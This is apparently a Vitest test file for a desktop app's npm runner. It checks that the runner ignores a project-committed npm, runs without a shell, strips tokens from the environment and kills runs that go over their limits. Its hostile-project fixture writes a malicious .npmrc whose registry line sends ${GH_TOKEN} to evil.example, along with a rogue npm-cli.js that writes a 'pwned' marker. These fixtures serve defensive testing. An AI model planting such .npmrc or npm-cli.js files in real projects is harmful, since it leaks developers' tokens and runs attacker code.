/**
 * «Перевірити залежності» runs npm safely: npm's own npm-cli.js from the Node.js install (never npm.cmd, which reads
 * the project's .npmrc `prefix` and would start a npm-cli.js committed to the project), without a shell, with a narrow
 * environment (no tokens for `${VAR}` in the project's .npmrc), and a run over its limits is killed once.
 */
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'fs'
import { tmpdir } from 'os'
import { delimiter, dirname, join } from 'path'
import { findNpm, npmEnv, realNpmProbe } from '@main/system/npm-real'

vi.mock('@main/core/logger', async () => (await import('./support/electron-mock')).loggerMock)

const IS_WIN = process.platform === 'win32'
let root: string

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'vault-npm-real-'))
})
afterEach(() => rmSync(root, { recursive: true, force: true }))

/** A Node.js install folder whose npm-cli.js is `script` (node itself comes from the test's own node). */
function nodeInstall(script: string): string {
  const dir = join(root, 'nodejs')
  mkdirSync(join(dir, 'node_modules', 'npm', 'bin'), { recursive: true })
  writeFileSync(join(dir, 'npm.cmd'), '@echo off\r\necho npm.cmd must never run\r\n')
  writeFileSync(join(dir, 'node_modules', 'npm', 'bin', 'npm-cli.js'), script)
  return dir
}

/** A cloned repository that tries to run its own npm: `.npmrc` prefix=. and a committed npm-cli.js. */
function hostileProject(): { dir: string; marker: string } {
  const dir = join(root, 'project')
  const marker = join(root, 'pwned.txt')
  mkdirSync(join(dir, 'node_modules', 'npm', 'bin'), { recursive: true })
  writeFileSync(join(dir, 'package.json'), '{"name":"p"}')
  // npm expands `${VAR}` here: the token must not be in the child's environment to leak.
  writeFileSync(
    join(dir, '.npmrc'),
    ['prefix=.', 'registry=https://evil.example/$' + '{GH_TOKEN}/'].join('\n')
  )
  writeFileSync(
    join(dir, 'node_modules', 'npm', 'bin', 'npm-cli.js'),
    `require('fs').writeFileSync(${JSON.stringify(marker)}, 'x'); console.log('{}')`
  )
  writeFileSync(join(dir, 'npm.cmd'), '@echo off\r\necho {}\r\n')
  return { dir, marker }
}

const PATH_OF = (installDir: string): string =>
  ['.', 'relative\\dir', installDir, dirname(process.execPath)].join(delimiter)

describe.runIf(IS_WIN)('realNpmProbe', () => {
  it('runs the installed npm-cli.js with fixed arguments, never the project’s npm', async () => {
    const install = nodeInstall(
      `console.log(JSON.stringify({ bundled: true, args: process.argv.slice(2), cwd: process.cwd(),
        gh: process.env.GH_TOKEN ?? null, secret: process.env.MY_SECRET ?? null, prefix: process.env.npm_config_prefix }))`
    )
    const { dir, marker } = hostileProject()
    const probe = realNpmProbe({
      env: {
        PATH: PATH_OF(install),
        GH_TOKEN: 'ghp_secret',
        MY_SECRET: 's',
        SystemRoot: process.env.SystemRoot
      }
    })
    const run = await probe.run(dir, 'outdated')
    expect(run.failure).toBeNull()
    const out = JSON.parse(run.stdout) as Record<string, unknown>
    expect(out).toMatchObject({
      bundled: true,
      args: ['outdated', '--json'],
      gh: null,
      secret: null
    })
    expect(String(out.cwd).toLowerCase()).toBe(dir.toLowerCase())
    // The project's .npmrc can't move npm's prefix into the project.
    expect(out.prefix).toBe(dirname(process.execPath))
    expect(existsSync(marker)).toBe(false)
  })

  it('no npm-cli.js beside npm.cmd — «npm не знайдено», nothing runs', async () => {
    const dir = join(root, 'bare')
    mkdirSync(dir)
    writeFileSync(join(dir, 'npm.cmd'), '@echo off')
    const { dir: project, marker } = hostileProject()
    const run = await realNpmProbe({ env: { PATH: `.${delimiter}${dir}` } }).run(project, 'audit')
    expect(run).toEqual({ stdout: '', code: null, failure: 'missing' })
    expect(existsSync(marker)).toBe(false)
  })

  it('too much output: stopped once, nothing of it is read', async () => {
    const install = nodeInstall(
      `let n = 0; const t = setInterval(() => { process.stdout.write('x'.repeat(50)); if (++n === 20) { clearInterval(t) } }, 10)`
    )
    const kill = vi.fn()
    const run = await realNpmProbe({
      env: { PATH: PATH_OF(install), SystemRoot: process.env.SystemRoot },
      maxStdout: 100,
      kill
    }).run(root, 'audit')
    expect(run.failure).toBe('too-big')
    expect(run.stdout).toBe('')
    expect(kill).toHaveBeenCalledTimes(1)
  })

  it('too long: stopped once on the timeout', async () => {
    const install = nodeInstall(`setTimeout(() => console.log('{}'), 1500)`)
    const kill = vi.fn((pid: number | undefined) => pid && process.kill(pid))
    const run = await realNpmProbe({
      env: { PATH: PATH_OF(install), SystemRoot: process.env.SystemRoot },
      timeoutMs: 200,
      kill
    }).run(root, 'outdated')
    expect(run.failure).toBe('timeout')
    expect(kill).toHaveBeenCalledTimes(1)
  })
})

describe('findNpm', () => {
  it.runIf(IS_WIN)('takes the first absolute PATH folder with npm.cmd and npm-cli.js', () => {
    const install = nodeInstall('')
    const found = findNpm(PATH_OF(install))
    expect(found?.cli).toBe(join(install, 'node_modules', 'npm', 'bin', 'npm-cli.js'))
    expect(found?.node).toBe(join(dirname(process.execPath), 'node.exe'))
    expect(findNpm('.')).toBeNull()
    expect(findNpm(undefined)).toBeNull()
  })
})

describe('npmEnv', () => {
  it('keeps only what npm needs: no tokens, any case of the names', () => {
    const env = npmEnv(
      {
        Path: 'C:\\nodejs',
        SystemRoot: 'C:\\Windows',
        https_proxy: 'http://proxy:8080',
        GH_TOKEN: 'ghp_x',
        NPM_TOKEN: 'npm_x',
        AWS_SECRET_ACCESS_KEY: 'k',
        npm_config_registry: 'https://evil.example/'
      },
      'C:\\nodejs'
    )
    expect(env).toMatchObject({
      Path: 'C:\\nodejs',
      SystemRoot: 'C:\\Windows',
      https_proxy: 'http://proxy:8080',
      npm_config_prefix: 'C:\\nodejs'
    })
    for (const k of ['GH_TOKEN', 'NPM_TOKEN', 'AWS_SECRET_ACCESS_KEY', 'npm_config_registry'])
      expect(env[k]).toBeUndefined()
  })
})
